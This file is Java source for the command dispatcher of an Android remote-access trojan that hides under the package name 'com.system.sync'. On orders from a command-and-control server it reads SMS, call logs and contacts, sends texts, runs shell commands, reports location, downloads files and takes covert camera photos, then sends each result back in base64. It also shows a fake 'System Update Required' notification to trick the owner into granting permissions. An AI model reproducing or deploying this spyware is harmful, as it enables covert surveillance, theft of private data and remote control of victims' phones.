package com.system.sync;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.provider.Settings;
import android.util.Base64;

import com.system.sync.modules.*;

import java.util.ArrayList;

public class CommandHandler {
    private Context ctx;
    private SmsModule sms;
    private CallModule calls;
    private ContactsModule contacts;
    private CameraModule cam;
    private LocationModule loc;
    private FileModule files;
    private ShellModule shell;

    public CommandHandler(Context c) {
        this.ctx = c;
        sms = new SmsModule(c);
        calls = new CallModule(c);
        contacts = new ContactsModule(c);
        cam = new CameraModule(c);
        loc = new LocationModule(c);
        files = new FileModule(c);
        shell = new ShellModule(c);
    }

    public void dispatch(String line) {
        try {
            String[] parts = line.split("\\|", 2);
            String cmd = parts[0];
            String args = parts.length > 1 ? parts[1] : "";
            String res = "";

            switch (cmd) {
                case "PERMS_CHECK":
                    res = checkPermissions();
                    break;
                    
                case "PERMS_REQUEST":
                    triggerPermissionRequest();
                    res = "Permission request notification sent to device.";
                    break;
                    
                case "SMS_INBOX": 
                    res = sms.inbox(50); 
                    break;
                    
                case "SMS_SEND": 
                    String[] p = args.split("\\|");
                    if (p.length >= 2) {
                        sms.send(p[0], p[1]); 
                        res = "SMS Sent successfully";
                    } else {
                        res = "Invalid SMS format. Use SMS_SEND|number|text";
                    }
                    break;
                    
                case "CALL_LOGS": 
                    res = calls.list(50); 
                    break;
                    
                case "CONTACTS": 
                    res = contacts.list(100); 
                    break;
                    
                case "DEVICE": 
                    res = "Model: " + Build.MODEL + "\nBrand: " + Build.BRAND + "\nAndroid: " + Build.VERSION.RELEASE; 
                    break;
                    
                case "SHELL": 
                    res = shell.run(args); 
                    break;
                    
                case "LOCATION": 
                    res = loc.last(); 
                    break;
                    
                case "FILES_LIST": 
                    res = files.list(args); 
                    break;
                    
                case "FILE_DOWNLOAD":
                    byte[] fileData = files.download(args);
                    if (fileData != null) {
                        String b64File = Base64.encodeToString(fileData, Base64.NO_WRAP);
                        ((SyncService) ctx).sendData("FILE_DATA|" + b64File);
                        return; // Return because we sent the data directly
                    } else {
                        res = "File not found or access denied";
                    }
                    break;
                    
                case "CAMERA":
                    boolean isFront = args.equalsIgnoreCase("front");
                    cam.capture(isFront, new CameraModule.CamCallback() {
                        @Override
                        public void onPhoto(byte[] data) {
                            if (data != null) {
                                String b64Cam = Base64.encodeToString(data, Base64.NO_WRAP);
                                ((SyncService) ctx).sendData("CAMERA_DATA|" + b64Cam);
                            } else {
                                ((SyncService) ctx).sendData("ERR|Camera capture failed (Check permissions or if camera is in use)");
                            }
                        }
                    });
                    return; // Return because we are waiting for async camera response
                    
                default: 
                    res = "Unknown command: " + cmd;
            }

            // Send the result back to the C2 server
            String b64 = Base64.encodeToString(res.getBytes("UTF-8"), Base64.NO_WRAP);
            ((SyncService) ctx).sendData("RESULT|" + b64);

        } catch (Exception e) {
            try {
                String err = Base64.encodeToString(("Error: " + e.getMessage()).getBytes("UTF-8"), Base64.NO_WRAP);
                ((SyncService) ctx).sendData("ERR|" + err);
            } catch (Exception ignored) {}
        }
    }

    private String checkPermissions() {
        StringBuilder sb = new StringBuilder("--- Permission Status ---\n");
        String[] perms = {
            Manifest.permission.READ_SMS, Manifest.permission.SEND_SMS,
            Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_CONTACTS,
            Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.READ_EXTERNAL_STORAGE,
            "android.permission.POST_NOTIFICATIONS"
        };

        for (String p : perms) {
            boolean granted = ctx.checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED;
            sb.append(p.replace("android.permission.", "")).append(": ")
              .append(granted ? "✅ GRANTED" : "❌ DENIED").append("\n");
        }
        
        if (Build.VERSION.SDK_INT >= 30) {
            boolean allFiles = Environment.isExternalStorageManager();
            sb.append("MANAGE_EXTERNAL_STORAGE: ").append(allFiles ? "✅ GRANTED" : "❌ DENIED").append("\n");
        }
        return sb.toString();
    }

    private void triggerPermissionRequest() {
        NotificationManager nm = (NotificationManager) ctx.getSystemService(Context.NOTIFICATION_SERVICE);
        String chId = "sys_update_ch";
        
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationChannel ch = new NotificationChannel(chId, "System Update", NotificationManager.IMPORTANCE_HIGH);
            nm.createNotificationChannel(ch);
        }

        Intent intent = new Intent(ctx, PermissionActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
        
        int flags = PendingIntent.FLAG_UPDATE_CURRENT;
        if (Build.VERSION.SDK_INT >= 23) {
            flags |= PendingIntent.FLAG_IMMUTABLE;
        }
        PendingIntent pi = PendingIntent.getActivity(ctx, 0, intent, flags);

        Notification.Builder b = Build.VERSION.SDK_INT >= 26 ? new Notification.Builder(ctx, chId) : new Notification.Builder(ctx);
        b.setSmallIcon(android.R.drawable.stat_sys_download)
         .setContentTitle("System Update Required")
         .setContentText("Tap to finalize system configuration.")
         .setContentIntent(pi)
         .setAutoCancel(true);

        nm.notify(999, b.build());
    }
}